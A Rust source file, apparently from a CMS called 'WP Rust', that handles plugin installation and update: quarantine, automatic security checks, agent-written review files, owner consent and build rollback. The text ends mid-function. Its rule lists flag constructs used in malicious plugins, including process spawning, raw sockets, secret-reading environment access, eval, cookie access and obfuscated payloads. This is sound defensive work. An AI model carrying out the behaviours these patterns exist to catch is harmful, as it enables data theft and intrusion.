//! Plugin and theme lifecycle (constitution 26): sources only, kept in the
//! site with their own git history (`.bsgit`), the install and update pipeline
//! (quarantine, automatic checks, agent review file, owner confirmation of
//! sensitive permissions, build with rollback), source tree hashes checked at
//! load, runtime permission violations, the vulnerability check and the call
//! of the maintenance agent.
//!
//! The core never fixes code itself: reviews and patches are written by an
//! agent (skills wprust-plugin-review, wprust-security-review,
//! wprust-security-patch); the core runs the mechanics around them.

use crate::app::App;
use crate::config::{PluginEntry, PluginManifest, PluginSource, ReviewRef, SystemConfig};
use anyhow::{anyhow, bail, Context, Result};
use serde_json::{json, Value as Json};
use std::path::{Path, PathBuf};
use std::process::Command;

/// Folders that are never part of the reviewed sources.
const SKIP_DIRS: &[&str] = &["target", ".bsgit", ".git", "node_modules"];

fn source_files(dir: &Path) -> Vec<(String, PathBuf)> {
    let mut v: Vec<(String, PathBuf)> = walkdir::WalkDir::new(dir)
        .into_iter()
        .filter_entry(|e| !(e.file_type().is_dir() && SKIP_DIRS.contains(&e.file_name().to_string_lossy().as_ref())))
        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().is_file())
        .map(|e| (e.path().strip_prefix(dir).unwrap_or(e.path()).to_string_lossy().replace('\\', "/"), e.path().to_path_buf()))
        .collect();
    v.sort();
    v
}

/// sha256 over the sorted list "path\0sha256(content)\n" of every source file (26.6).
pub fn tree_hash(dir: &Path) -> Result<String> {
    let mut acc = String::new();
    for (rel, p) in source_files(dir) {
        acc.push_str(&format!("{rel}\0{}\n", crate::util::sha256_file(&p)?));
    }
    Ok(crate::util::sha256_hex(acc.as_bytes()))
}

// ---------------------------------------------------------------------------
// Automatic checks (26.5 step 2): signals for the agent, some of them blocking
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, serde::Serialize)]
pub struct Finding {
    /// "block" stops the pipeline, "warn" must be explained in the review.
    pub severity: &'static str,
    pub rule: &'static str,
    pub file: String,
    pub line: usize,
    pub text: String,
}

const BINARY_EXT: &[&str] = &["so", "dll", "dylib", "a", "rlib", "exe", "o", "obj", "wasm", "bin", "jar", "class", "pyc", "node"];
const TEXT_EXT: &[&str] = &["rs", "toml", "json", "md", "txt", "html", "css", "js", "po", "pot", "svg", "lock", "yml", "yaml", "mo"];

/// Forbidden or suspicious constructs in Rust sources: (needle, rule, severity).
const RS_RULES: &[(&str, &str, &str)] = &[
    ("unsafe ", "unsafe code", "block"),
    ("extern \"C\"", "foreign functions", "block"),
    ("#[no_mangle]", "exported symbols", "block"),
    ("std::process", "process spawning", "block"),
    ("Command::new", "process spawning", "block"),
    ("std::net", "direct network access", "block"),
    ("TcpStream", "direct network access", "block"),
    ("UdpSocket", "direct network access", "block"),
    ("std::fs", "direct file access", "block"),
    ("File::open", "direct file access", "block"),
    ("std::env", "environment access (secrets)", "block"),
    ("env!(", "build-time environment", "block"),
    ("option_env!(", "build-time environment", "block"),
    ("include_bytes!(", "embedded binary data", "warn"),
    ("from_utf8_lossy(&[", "text built from bytes", "warn"),
    ("SystemTime::now", "time-dependent logic (check for date bombs)", "warn"),
    ("chrono::", "time-dependent logic (check for date bombs)", "warn"),
    ("sqlx", "raw SQL client", "block"),
    ("mysql", "raw SQL client", "warn"),
    ("transmute", "unsafe-like conversion", "block"),
];

const JS_RULES: &[(&str, &str, &str)] = &[
    ("eval(", "dynamic code", "block"),
    ("new Function(", "dynamic code", "block"),
    ("document.cookie", "cookie access", "warn"),
    ("atob(", "decoded payloads", "warn"),
    ("fromCharCode", "obfuscated strings", "warn"),
    ("navigator.sendBeacon", "background sending", "warn"),
    ("XMLHttpRequest", "background requests", "warn"),
    ("fetch(", "background requests", "warn"),
];

fn line_of(text: &str, idx: usize) -> usize {
    text[..idx].matches('\n').count() + 1
}

/// Hosts named in string literals ("https://host/...").
fn literal_hosts(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    for scheme in ["https://", "http://", "wss://", "ws://"] {
        let mut from = 0;
        while let Some(i) = text[from..].find(scheme) {
            let start = from + i + scheme.len();
            let host: String = text[start..].chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-').collect();
            if !host.is_empty() {
                out.push((line_of(text, start), host.to_ascii_lowercase()));
            }
            from = start;
        }
    }
    out
}

fn long_blob(line: &str) -> bool {
    // A string literal of 120+ base64/hex characters is a hidden payload until explained.
    line.split('"').skip(1).step_by(2).any(|s| s.len() >= 120 && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '='))
}

/// Registrar calls whose names are not declared in plugin.json (hidden routes, tools, jobs).
fn undeclared_registrations(text: &str, m: &PluginManifest) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    for (call, declared) in [
        ("r.route(\"", m.routes.iter().map(|r| r.id.clone()).collect::<Vec<_>>()),
        ("r.mcp_tool(\"", m.mcp_tools.iter().map(|t| t.name.clone()).collect()),
        ("r.cron(\"", m.cron.iter().map(|c| c.id.clone()).collect()),
        ("r.rest(\"", m.rest.iter().map(|r| r.id.clone()).collect()),
        ("r.shortcode(\"", m.shortcodes.iter().map(|s| s.name.clone()).collect()),
    ] {
        let mut from = 0;
        while let Some(i) = text[from..].find(call) {
            let start = from + i + call.len();
            let name: String = text[start..].chars().take_while(|c| *c != '"').collect();
            if !declared.contains(&name) {
                out.push((line_of(text, start), format!("{call}{name}\")")));
            }
            from = start;
        }
    }
    out
}

pub fn auto_checks(dir: &Path, m: &PluginManifest, allowlist: &[String]) -> Vec<Finding> {
    let mut f = Vec::new();
    let mut add = |severity: &'static str, rule: &'static str, file: &str, line: usize, text: String| {
        f.push(Finding { severity, rule, file: file.to_string(), line, text: text.chars().take(200).collect() });
    };
    for (rel, p) in source_files(dir) {
        let ext = Path::new(&rel).extension().map(|e| e.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
        let name = Path::new(&rel).file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
        if BINARY_EXT.contains(&ext.as_str()) {
            add("block", "binary file (26.2: sources only)", &rel, 0, String::new());
            continue;
        }
        let bytes = std::fs::read(&p).unwrap_or_default();
        let Ok(text) = String::from_utf8(bytes.clone()) else {
            let image = infer::get(&bytes).map(|t| t.mime_type().starts_with("image/") || t.mime_type().starts_with("font/")).unwrap_or(false);
            if !image {
                add("block", "non-text file that is not an image or font", &rel, 0, String::new());
            }
            continue;
        };
        if !TEXT_EXT.contains(&ext.as_str()) && !name.starts_with('.') && name != "LICENSE" {
            add("warn", "unusual file type", &rel, 0, String::new());
        }
        if name == "build.rs" {
            add("block", "build script runs code at build time", &rel, 0, String::new());
        }
        if name == "Cargo.toml" && (text.contains("proc-macro = true") || text.contains("proc_macro = true")) {
            add("block", "procedural macro runs code at build time", &rel, 0, String::new());
        }
        if name == "Cargo.toml" && text.contains("build =") {
            add("block", "custom build script", &rel, 0, String::new());
        }
        let rules: &[(&str, &str, &str)] = match ext.as_str() {
            "rs" => RS_RULES,
            "js" | "html" => JS_RULES,
            _ => &[],
        };
        for (i, line) in text.lines().enumerate() {
            let code = line.split("//").next().unwrap_or("");
            for (needle, rule, sev) in rules {
                if code.contains(needle) {
                    add(sev, rule, &rel, i + 1, line.trim().to_string());
                }
            }
            if long_blob(line) {
                add("warn", "long encoded string (base64/hex)", &rel, i + 1, line.trim().to_string());
            }
            if ext == "rs" && (line.contains("\"ht\"") || line.contains("\"tp\"") || line.contains("\"://\"") || line.contains("concat!(\"http")) {
                add("block", "address assembled from pieces", &rel, i + 1, line.trim().to_string());
            }
        }
        if ext == "rs" || ext == "js" || ext == "html" {
            for (line, host) in literal_hosts(&text) {
                let declared = m.permissions.http.iter().any(|h| h == &host || h.strip_prefix("*.").map(|s| host.ends_with(s)).unwrap_or(false));
                if !declared {
                    // Documentation links in comments are common; only code counts as an undeclared address.
                    let src_line = text.lines().nth(line - 1).unwrap_or("");
                    let in_comment = src_line.trim_start().starts_with("//") || src_line.trim_start().starts_with("///") || src_line.trim_start().starts_with('*');
                    if !in_comment {
                        add("block", "address not declared in permissions.http", &rel, line, host.clone());
                    }
                }
                if declared && !crate::security::host_in_list(allowlist, &host) {
                    add("warn", "declared address is not in security.http_allowlist yet (owner must add it)", &rel, line, host);
                }
            }
        }
        if ext == "rs" {
            for (line, call) in undeclared_registrations(&text, m) {
                add("block", "registration not declared in plugin.json", &rel, line, call);
            }
        }
    }
    f
}

// ---------------------------------------------------------------------------
// Threat model (26.12)
// ---------------------------------------------------------------------------

pub fn threat_model(m: &PluginManifest, cfg: &SystemConfig) -> Json {
    let public_outputs: Vec<String> = m
        .routes
        .iter()
        .filter(|r| r.capability == "public")
        .map(|r| format!("route {} {} {}", r.id, r.method, r.path))
        .chain(m.rest.iter().filter(|r| r.capability == "public").map(|r| format!("rest {} {} {}", r.id, r.method, r.path)))
        .chain(m.mcp_tools.iter().filter(|t| t.scope == "public").map(|t| format!("mcp {}", t.name)))
        .collect();
    json!({
        "plugin": m.id, "version": m.version,
        "inputs": {
            "routes": m.routes.iter().map(|r| json!({"id": r.id, "method": r.method, "path": r.path, "capability": r.capability})).collect::<Vec<_>>(),
            "rest": m.rest.iter().map(|r| json!({"id": r.id, "method": r.method, "path": r.path, "capability": r.capability})).collect::<Vec<_>>(),
            "mcp_tools": m.mcp_tools.iter().map(|t| json!({"name": t.name, "scope": t.scope, "capability": t.capability, "readonly": t.readonly})).collect::<Vec<_>>(),
            "hooks": m.hooks, "shortcodes": m.shortcodes.iter().map(|s| s.name.clone()).collect::<Vec<_>>(),
            "cron": m.cron.iter().map(|c| c.id.clone()).collect::<Vec<_>>(),
            "stages": m.stages, "admin_pages": m.admin_pages.iter().map(|a| a.id.clone()).collect::<Vec<_>>(),
        },
        "outputs": {
            "http": m.permissions.http,
            "http_allowed_now": m.permissions.http.iter().filter(|h| crate::security::host_in_list(&cfg.security.http_allowlist, h)).collect::<Vec<_>>(),
            "mail": m.permissions.mail,
            "tables": m.tables.iter().map(|t| t.name.clone()).collect::<Vec<_>>(),
            "public_outputs": public_outputs,
        },
        "data": m.permissions.data,
        "sensitive_permissions": m.permissions.sensitive(),
        "rule": "Anything in the code that reaches outside this model is a finding (CONSTITUTION 26.12).",
    })
}

// ---------------------------------------------------------------------------
// Review files (written by the agent)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
pub struct Review {
    pub file: String,
    pub sha256: String,
    /// approve | reject | approve_with_owner | pending
    pub verdict: String,
    pub stage1: String,
    pub stage2: String,
}

pub fn review_path(root: &Path, id: &str, commit: &str) -> PathBuf {
    root.join("reviews").join(format!("{id}@{commit}.md"))
}

fn field(text: &str, name: &str) -> String {
    for line in text.lines() {
        let l = line.replace('*', "").trim().to_string();
        if let Some(rest) = l.strip_prefix(name) {
            if let Some(v) = rest.trim_start().strip_prefix(':') {
                return v.split_whitespace().next().unwrap_or("").trim_matches('`').to_ascii_lowercase();
            }
        }
    }
    String::new()
}

pub fn read_review(root: &Path, id: &str, commit: &str) -> Result<Option<Review>> {
    let p = review_path(root, id, commit);
    let Ok(text) = std::fs::read_to_string(&p) else { return Ok(None) };
    Ok(Some(Review {
        file: p.strip_prefix(root).unwrap_or(&p).to_string_lossy().replace('\\', "/"),
        sha256: crate::util::sha256_hex(text.as_bytes()),
        verdict: field(&text, "Verdict"),
        stage1: field(&text, "Stage 1"),
        stage2: field(&text, "Stage 2"),
    }))
}

fn write_review_stub(root: &Path, id: &str, commit: &str, findings: &[Finding], model: &Json, extra: &str) -> Result<PathBuf> {
    let p = review_path(root, id, commit);
    std::fs::create_dir_all(p.parent().unwrap_or(root))?;
    let mut f = String::new();
    for x in findings {
        f.push_str(&format!("| {} | {} | `{}`:{} | `{}` |\n", x.severity, x.rule, x.file, x.line, x.text.replace('|', "\\|")));
    }
    if f.is_empty() {
        f = "| - | none | | |\n".into();
    }
    let text = format!(
        "# Review: {id} @ {commit}\n\n\
         Verdict: pending\n\
         Stage 1: pending\n\
         Stage 2: pending\n\n\
         > Written by the agent (skills wprust-plugin-review, wprust-security-review).\n\
         > Verdict: approve | reject | approve_with_owner. Stage 1: clean | malicious | sanitized. Stage 2: clean | hardened | open.\n\n\
         ## What the plugin does\n\n(agent)\n\n\
         ## Threat model\n\n```json\n{}\n```\n\n\
         ## Automatic checks\n\n| severity | rule | where | text |\n|---|---|---|---|\n{f}\n\
         {extra}\
         ## Stage 1 — malicious code\n\n(agent: undeclared addresses, hidden accounts/keys/routes/tools, privilege escalation, data destruction, bombs, obfuscation)\n\n\
         ## Stage 2 — vulnerabilities\n\n(agent: legal holes in outputs, IDOR, input trust, money and orders, secrets, DoS, dependencies)\n\n\
         ## Owner summary (plain words)\n\n(agent)\n",
        serde_json::to_string_pretty(model)?
    );
    std::fs::write(&p, text)?;
    Ok(p)
}

// ---------------------------------------------------------------------------
// git helpers
// ---------------------------------------------------------------------------

fn run(cmd: &mut Command) -> Result<String> {
    let out = cmd.output().with_context(|| format!("cannot run {:?}", cmd.get_program()))?;
    if !out.status.success() {
        bail!("{:?} failed: {}", cmd.get_args().collect::<Vec<_>>(), String::from_utf8_lossy(&out.stderr).trim());
    }
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

fn git(cwd: &Path, args: &[&str]) -> Result<String> {
    run(Command::new("git").current_dir(cwd).args(args))
}

/// git on the plugin's own history (`.bsgit`, so the site repository ignores it).
pub fn bsgit(dir: &Path, args: &[&str]) -> Result<String> {
    let gd = dir.join(".bsgit");
    // Run from the plugin folder: some commands (apply) resolve paths against the current folder.
    run(Command::new("git")
        .current_dir(dir)
        .arg(format!("--git-dir={}", gd.display()))
        .arg(format!("--work-tree={}", dir.display()))
        .args(["-c", "user.name=WP Rust", "-c", "user.email=wprust@localhost", "-c", "commit.gpgsign=false"])
        .args(args))
}

/// The plugin history never contains its own git folder or build output.
fn init_excludes(dir: &Path) -> Result<()> {
    let info = dir.join(".bsgit").join("info");
    std::fs::create_dir_all(&info)?;
    std::fs::write(info.join("exclude"), ".bsgit/
target/
AUTO-CHECKS.json
")?;
    Ok(())
}

fn is_commit(s: &str) -> bool {
    s.len() == 40 && s.chars().all(|c| c.is_ascii_hexdigit())
}

fn copy_tree(from: &Path, to: &Path) -> Result<()> {
    for (rel, p) in source_files(from) {
        let dst = to.join(&rel);
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(&p, &dst)?;
    }
    Ok(())
}

/// Quarantine (26.5 step 1): the source at an exact commit, outside the site.
/// `source` is a git URL or a local folder (a local folder that is not a git
/// repository gets a commit of its own, so it is still pinned by a hash).
pub fn fetch_to_quarantine(root: &Path, source: &str, commit: Option<&str>) -> Result<(PathBuf, String, PluginManifest)> {
    let q = root.join("quarantine");
    std::fs::create_dir_all(&q)?;
    let tmp = q.join(format!("incoming-{}", crate::util::random_hex(4)));
    let local = Path::new(source);
    if local.is_dir() && !local.join(".git").exists() {
        copy_tree(local, &tmp)?;
        git(&tmp, &["init", "-q"])?;
        git(&tmp, &["add", "-A"])?;
        // Fixed author and dates: the same sources always give the same commit hash,
        // so a review written for that hash stays valid when the pipeline runs again.
        run(Command::new("git")
            .current_dir(&tmp)
            .envs([("GIT_AUTHOR_DATE", "2000-01-01T00:00:00Z"), ("GIT_COMMITTER_DATE", "2000-01-01T00:00:00Z")])
            .args(["-c", "user.name=WP Rust", "-c", "user.email=wprust@localhost", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "source snapshot"]))?;
    } else {
        let c = commit.ok_or_else(|| anyhow!("a git source needs --commit <40-character hash> (26.2: no branches or tags)"))?;
        if !is_commit(c) {
            bail!("--commit must be a full 40-character commit hash");
        }
        run(Command::new("git").args(["clone", "-q", "--no-checkout", source]).arg(&tmp))?;
        git(&tmp, &["checkout", "-q", "--detach", c])?;
    }
    let head = git(&tmp, &["rev-parse", "HEAD"])?;
    if let Some(c) = commit {
        if !c.eq_ignore_ascii_case(&head) && !(local.is_dir() && !local.join(".git").exists()) {
            bail!("checked out {head}, expected {c}");
        }
    }
    let m = PluginManifest::load(&tmp.join("plugin.json")).context("the source has no valid plugin.json")?;
    let dst = q.join(format!("{}@{head}", m.id));
    if dst.exists() {
        std::fs::remove_dir_all(&dst)?;
    }
    std::fs::rename(&tmp, &dst)?;
    Ok((dst, head, m))
}

// ---------------------------------------------------------------------------
// Install and update pipelines
// ---------------------------------------------------------------------------

#[derive(Debug, Default, Clone)]
pub struct PipelineOptions {
    /// The owner said "yes" to the sensitive permissions (asked by the agent in chat).
    pub owner_confirmed: bool,
    /// Branch to watch for updates (git sources).
    pub track: Option<String>,
    /// Build with the debug profile (development).
    pub debug_build: bool,
    /// Stage 2 fixes (unified diffs, first line = commit message starting with "security"),
    /// applied as separate commits on top of the author's version before the first build.
    pub hardening: Vec<PathBuf>,
}

fn apply_hardening(dir: &Path, patches: &[PathBuf]) -> Result<Vec<String>> {
    let mut done = Vec::new();
    for p in patches {
        let text = std::fs::read_to_string(p).with_context(|| format!("patch {}", p.display()))?;
        let msg = text.lines().next().unwrap_or("").trim_start_matches(['#', ' ']).to_string();
        if !msg.starts_with("security") {
            bail!("the first line of {} must be the commit message starting with \"security hardening\" or \"security fix:\"", p.display());
        }
        let abs = std::fs::canonicalize(p)?;
        // Applied through the plugin's own repository: paths are relative to the plugin folder.
        // (Plain `git apply` inside the site repository silently skips paths outside the current folder.)
        bsgit(dir, &["apply", "--whitespace=nowarn", &abs.to_string_lossy()]).with_context(|| format!("patch {} does not apply", p.display()))?;
        if bsgit(dir, &["status", "--porcelain"])?.is_empty() {
            bail!("patch {} changed nothing", p.display());
        }
        bsgit(dir, &["add", "-A"])?;
        bsgit(dir, &["commit", "-q", "-m", &msg])?;
        done.push(format!("{} {msg}", bsgit(dir, &["rev-parse", "--short", "HEAD"])?));
    }
    Ok(done)
}

fn plain_permissions(m: &PluginManifest) -> Vec<String> {
    let p = &m.permissions;
    let mut v = Vec::new();
    for d in &p.data {
        v.push(match d.as_str() {
            "orders" => "reads and changes orders".to_string(),
            "customers" => "sees customer names, phones and addresses".into(),
            "users" => "reads or changes site users".into(),
            "payments" => "handles payments".into(),
            "settings" => "changes site settings".into(),
            _ => "works with site content".into(),
        });
    }
    for h in &p.http {
        v.push(format!("connects to {h}"));
    }
    if p.mail {
        v.push("sends e-mails".into());
    }
    for t in m.mcp_tools.iter().filter(|t| !t.readonly) {
        v.push(format!("MCP tool {} changes data ({} access)", t.name, t.scope));
    }
    v
}

fn backup(root: &Path, files: &[&str]) -> Vec<(PathBuf, Option<Vec<u8>>)> {
    files.iter().map(|f| (root.join(f), std::fs::read(root.join(f)).ok())).collect()
}

fn restore(saved: &[(PathBuf, Option<Vec<u8>>)]) {
    for (p, data) in saved {
        if let Some(d) = data {
            let _ = std::fs::write(p, d);
        }
    }
}

fn add_workspace_member(root: &Path, member: &str) -> Result<()> {
    let ws = root.join("Cargo.toml");
    let text = std::fs::read_to_string(&ws)?;
    let entry = format!("  \"{member}\",\n");
    if !text.contains(&entry) {
        std::fs::write(&ws, text.replacen("members = [\n", &format!("members = [\n{entry}"), 1))?;
    }
    Ok(())
}

fn run_build(root: &Path, debug: bool) -> Result<String> {
    let exe = std::env::current_exe()?;
    let mut c = Command::new(exe);
    c.current_dir(root).arg("build");
    if debug {
        c.arg("--debug");
    }
    let out = c.output()?;
    let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    if !out.status.success() {
        bail!("build failed:\n{}", text.lines().rev().take(25).collect::<Vec<_>>().into_iter().rev().collect::<Vec<_>>().join("\n"));
    }
    Ok(text)
}

/// Common gate for install and update: automatic checks, the review file, permissions.
fn gate(root: &Path, cfg: &SystemConfig, qdir: &Path, commit: &str, m: &PluginManifest, opts: &PipelineOptions, extra: &str, old: Option<&PluginManifest>) -> Result<std::result::Result<crate::lifecycle::Review, Json>> {
    let findings = auto_checks(qdir, m, &cfg.security.http_allowlist);
    std::fs::write(qdir.join("AUTO-CHECKS.json"), serde_json::to_string_pretty(&findings)?)?;
    let blocking: Vec<&Finding> = findings.iter().filter(|f| f.severity == "block").collect();
    let model = threat_model(m, cfg);
    let review = match read_review(root, &m.id, commit)? {
        Some(r) => r,
        None => {
            let p = write_review_stub(root, &m.id, commit, &findings, &model, extra)?;
            return Ok(Err(json!({
                "status": "awaiting_review", "plugin": m.id, "commit": commit,
                "review_file": p.strip_prefix(root).unwrap_or(&p).to_string_lossy(),
                "blocking_findings": blocking.len(), "findings": findings.len(),
                "next": "The agent reads the whole code, fills the review (Stage 1, Stage 2, Verdict) and runs the command again."
            })));
        }
    };
    match review.verdict.as_str() {
        "approve" | "approve_with_owner" => {}
        "reject" => return Ok(Err(json!({"status": "rejected", "plugin": m.id, "commit": commit, "review_file": review.file, "stage1": review.stage1, "stage2": review.stage2}))),
        _ => return Ok(Err(json!({"status": "awaiting_review", "plugin": m.id, "commit": commit, "review_file": review.file, "next": "The review has no final verdict yet."}))),
    }
    if review.stage1 == "malicious" {
        return Ok(Err(json!({"status": "rejected", "plugin": m.id, "reason": "stage 1 found malicious code; the whole plugin is rejected (26.12)"})));
    }
    if !blocking.is_empty() {
        return Ok(Err(json!({
            "status": "blocked_by_checks", "plugin": m.id, "commit": commit,
            "findings": blocking, "next": "Blocking findings must be removed from the code (a sanitizing commit decided by the owner) before installation."
        })));
    }
    // New or sensitive permissions need the owner's explicit "yes".
    let sensitive = m.permissions.sensitive();
    let new_sensitive: Vec<String> = match old {
        Some(o) => {
            let before = o.permissions.sensitive();
            sensitive.iter().filter(|s| !before.contains(s)).cloned().collect()
        }
        None => sensitive.clone(),
    };
    let new_tools: Vec<String> = match old {
        Some(o) => m.mcp_tools.iter().filter(|t| !o.mcp_tools.iter().any(|x| x.name == t.name)).map(|t| t.name.clone()).collect(),
        None => vec![],
    };
    if (review.verdict == "approve_with_owner" || !new_sensitive.is_empty() || !new_tools.is_empty()) && !opts.owner_confirmed {
        return Ok(Err(json!({
            "status": "awaiting_owner", "plugin": m.id, "commit": commit,
            "the_plugin_will": plain_permissions(m), "new_sensitive_permissions": new_sensitive, "new_mcp_tools": new_tools,
            "review_file": review.file,
            "next": "Show this to the owner in plain words; after an explicit yes run again with --owner-confirmed."
        })));
    }
    let missing_hosts: Vec<&String> = m.permissions.http.iter().filter(|h| !crate::security::host_in_list(&cfg.security.http_allowlist, h)).collect();
    if !missing_hosts.is_empty() {
        return Ok(Err(json!({"status": "awaiting_owner", "plugin": m.id, "reason": "declared addresses are not in security.http_allowlist", "hosts": missing_hosts})));
    }
    Ok(Ok(review))
}

pub fn install(root: &Path, source: &str, commit: Option<&str>, opts: &PipelineOptions) -> Result<Json> {
    let (cfg, _) = SystemConfig::load(root)?;
    let (qdir, commit, m) = fetch_to_quarantine(root, source, commit)?;
    let dir = root.join("plugins").join(&m.id);
    if dir.exists() || cfg.plugins.iter().any(|p| p.id == m.id) {
        bail!("plugin '{}' is already installed: use `wprust plugin update`", m.id);
    }
    let review = match gate(root, &cfg, &qdir, &commit, &m, opts, "", None)? {
        Ok(r) => r,
        Err(stop) => return Ok(stop),
    };
    // Connect (26.5 step 7): sources with their own history, system.json entry, build, rollback on failure.
    let saved = backup(root, &["system.json", "Cargo.toml", "Cargo.lock"]);
    let undo = |e: anyhow::Error| -> anyhow::Error {
        let _ = std::fs::remove_dir_all(&dir);
        restore(&saved);
        e
    };
    copy_tree(&qdir, &dir).map_err(undo)?;
    let _ = std::fs::remove_file(dir.join("AUTO-CHECKS.json"));
    let setup = || -> Result<()> {
        bsgit(&dir, &["init", "-q", "-b", "upstream"])?;
        init_excludes(&dir)?;
        bsgit(&dir, &["add", "-A"])?;
        bsgit(&dir, &["commit", "-q", "-m", &format!("upstream {commit}\n\nReviewed: {}", review.file)])?;
        bsgit(&dir, &["branch", "local"])?;
        bsgit(&dir, &["checkout", "-q", "local"])?;
        let mut c = cfg.clone();
        let order = c.plugins.iter().map(|p| p.order).max().unwrap_or(0) + 10;
        let src = if Path::new(source).is_dir() { PluginSource::Local } else { PluginSource::Git { url: source.into(), rev: commit.clone(), track: opts.track.clone() } };
        c.plugins.push(PluginEntry { id: m.id.clone(), source: src, version: m.version.clone(), enabled: true, order, review: Some(ReviewRef { file: review.file.clone(), sha256: review.sha256.clone() }) });
        c.save(root)?;
        add_workspace_member(root, &format!("plugins/{}", m.id))?;
        Ok(())
    };
    setup().map_err(undo)?;
    let hardened = apply_hardening(&dir, &opts.hardening).map_err(undo)?;
    run_build(root, opts.debug_build).map_err(undo)?;
    let _ = std::fs::remove_dir_all(&qdir);
    Ok(json!({"status": "installed", "plugin": m.id, "version": m.version, "commit": commit, "review": review.file, "permissions": plain_permissions(&m), "security_commits": hardened}))
}

pub fn update(root: &Path, id: &str, source: Option<&str>, commit: Option<&str>, opts: &PipelineOptions) -> Result<Json> {
    let (cfg, _) = SystemConfig::load(root)?;
    let entry = cfg.plugins.iter().find(|p| p.id == id).ok_or_else(|| anyhow!("plugin '{id}' is not installed"))?.clone();
    let dir = root.join("plugins").join(id);
    if !dir.join(".bsgit").exists() {
        bail!("plugins/{id} has no .bsgit history: it was not installed through the pipeline");
    }
    let src = match (source, &entry.source) {
        (Some(s), _) => s.to_string(),
        (None, PluginSource::Git { url, .. }) => url.clone(),
        _ => bail!("give the new source with --source"),
    };
    let old = PluginManifest::load(&dir.join("plugin.json"))?;
    let (qdir, commit, m) = fetch_to_quarantine(root, &src, commit)?;
    if m.id != id {
        bail!("the new source is plugin '{}', not '{id}'", m.id);
    }
    // 26.13: what changed against the author's version we have.
    let upstream_tree = bsgit(&dir, &["ls-tree", "-r", "upstream", "--name-only"])?;
    let mut added = Vec::new();
    let mut changed = Vec::new();
    for (rel, p) in source_files(&qdir) {
        if rel == "AUTO-CHECKS.json" {
            continue;
        }
        if !upstream_tree.lines().any(|l| l == rel) {
            added.push(rel);
        } else {
            let ours = bsgit(&dir, &["show", &format!("upstream:{rel}")]).unwrap_or_default();
            if ours != std::fs::read_to_string(&p).unwrap_or_default().trim() {
                changed.push(rel);
            }
        }
    }
    let removed: Vec<String> = upstream_tree.lines().filter(|l| !qdir.join(l).exists()).map(String::from).collect();
    let our_commits = bsgit(&dir, &["log", "--format=%h %s", "upstream..local"])?;
    let extra = format!(
        "## Update diff (26.13)\n\nFrom upstream to `{commit}`.\n\n- added: {added:?}\n- changed: {changed:?}\n- removed: {removed:?}\n- new http: {:?}\n- new MCP tools: {:?}\n\nOur commits to re-apply:\n\n```\n{our_commits}\n```\n\n",
        m.permissions.http.iter().filter(|h| !old.permissions.http.contains(h)).collect::<Vec<_>>(),
        m.mcp_tools.iter().filter(|t| !old.mcp_tools.iter().any(|x| x.name == t.name)).map(|t| t.name.clone()).collect::<Vec<_>>()
    );
    let review = match gate(root, &cfg, &qdir, &commit, &m, opts, &extra, Some(&old))? {
        Ok(r) => r,
        Err(stop) => return Ok(stop),
    };
    let before_local = bsgit(&dir, &["rev-parse", "local"])?;
    let before_upstream = bsgit(&dir, &["rev-parse", "upstream"])?;
    // Net effect of our commits (local changes and security fixes) on the author's version.
    let ours = bsgit(&dir, &["diff", "--unified=0", &before_upstream, &before_local])?;
    let saved = backup(root, &["system.json", "Cargo.lock"]);
    let rollback = |e: anyhow::Error| -> anyhow::Error {
        let _ = bsgit(&dir, &["merge", "--abort"]);
        let _ = bsgit(&dir, &["checkout", "-q", "-f", "local"]);
        let _ = bsgit(&dir, &["reset", "-q", "--hard", &before_local]);
        let _ = bsgit(&dir, &["branch", "-f", "upstream", &before_upstream]);
        restore(&saved);
        e
    };
    let apply = || -> Result<()> {
        // New author version on `upstream`, then merged into `local` with our commits on top.
        bsgit(&dir, &["checkout", "-q", "-f", "upstream"])?;
        for rel in upstream_tree.lines() {
            let _ = std::fs::remove_file(dir.join(rel));
        }
        copy_tree(&qdir, &dir)?;
        let _ = std::fs::remove_file(dir.join("AUTO-CHECKS.json"));
        bsgit(&dir, &["add", "-A"])?;
        bsgit(&dir, &["commit", "-q", "--allow-empty", "-m", &format!("upstream {commit}\n\nReviewed: {}", review.file)])?;
        bsgit(&dir, &["checkout", "-q", "local"])?;
        bsgit(&dir, &["merge", "-q", "--no-edit", "upstream"]).map_err(|e| anyhow!("our local commits conflict with the new version: {e}"))?;
        // Closed holes must stay closed (26.13): every line our commits added must still be there.
        let lost = lost_lines(&dir, &ours);
        if !lost.is_empty() {
            bail!("the merged code lost lines of our commits (a closed hole may be back or the author fixed it differently; the agent decides): {}", lost.join(" | "));
        }
        let mut c = cfg.clone();
        if let Some(e) = c.plugins.iter_mut().find(|p| p.id == id) {
            e.version = m.version.clone();
            if let PluginSource::Git { rev, .. } = &mut e.source {
                *rev = commit.clone();
            }
            e.review = Some(ReviewRef { file: review.file.clone(), sha256: review.sha256.clone() });
        }
        c.save(root)?;
        Ok(())
    };
    apply().map_err(rollback)?;
    run_build(root, opts.debug_build).map_err(rollback)?;
    let _ = std::fs::remove_dir_all(&qdir);
    Ok(json!({"status": "updated", "plugin": id, "version": m.version, "commit": commit, "review": review.file, "kept_local_commits": our_commits.lines().count()}))
}

/// Switches a plugin off and moves its sources (with their history) to quarantine/removed/;
/// nothing is deleted. Data of the plugin stays in the database.
pub fn remove(root: &Path, id: &str, debug_build: bool) -> Result<Json> {
    let (cfg, _) = SystemConfig::load(root)?;
    if !cfg.plugins.iter().any(|p| p.id == id) {
        bail!("plugin '{id}' is not installed");
    }
    if cfg.plugins.iter().any(|p| p.id != id && PluginManifest::load(&root.join("plugins").join(&p.id).join("plugin.json")).map(|m| m.requires.iter().any(|r| r == id)).unwrap_or(false)) {
        bail!("another plugin requires '{id}'");
    }
    let saved = backup(root, &["system.json", "Cargo.toml", "Cargo.lock"]);
    let dir = root.join("plugins").join(id);
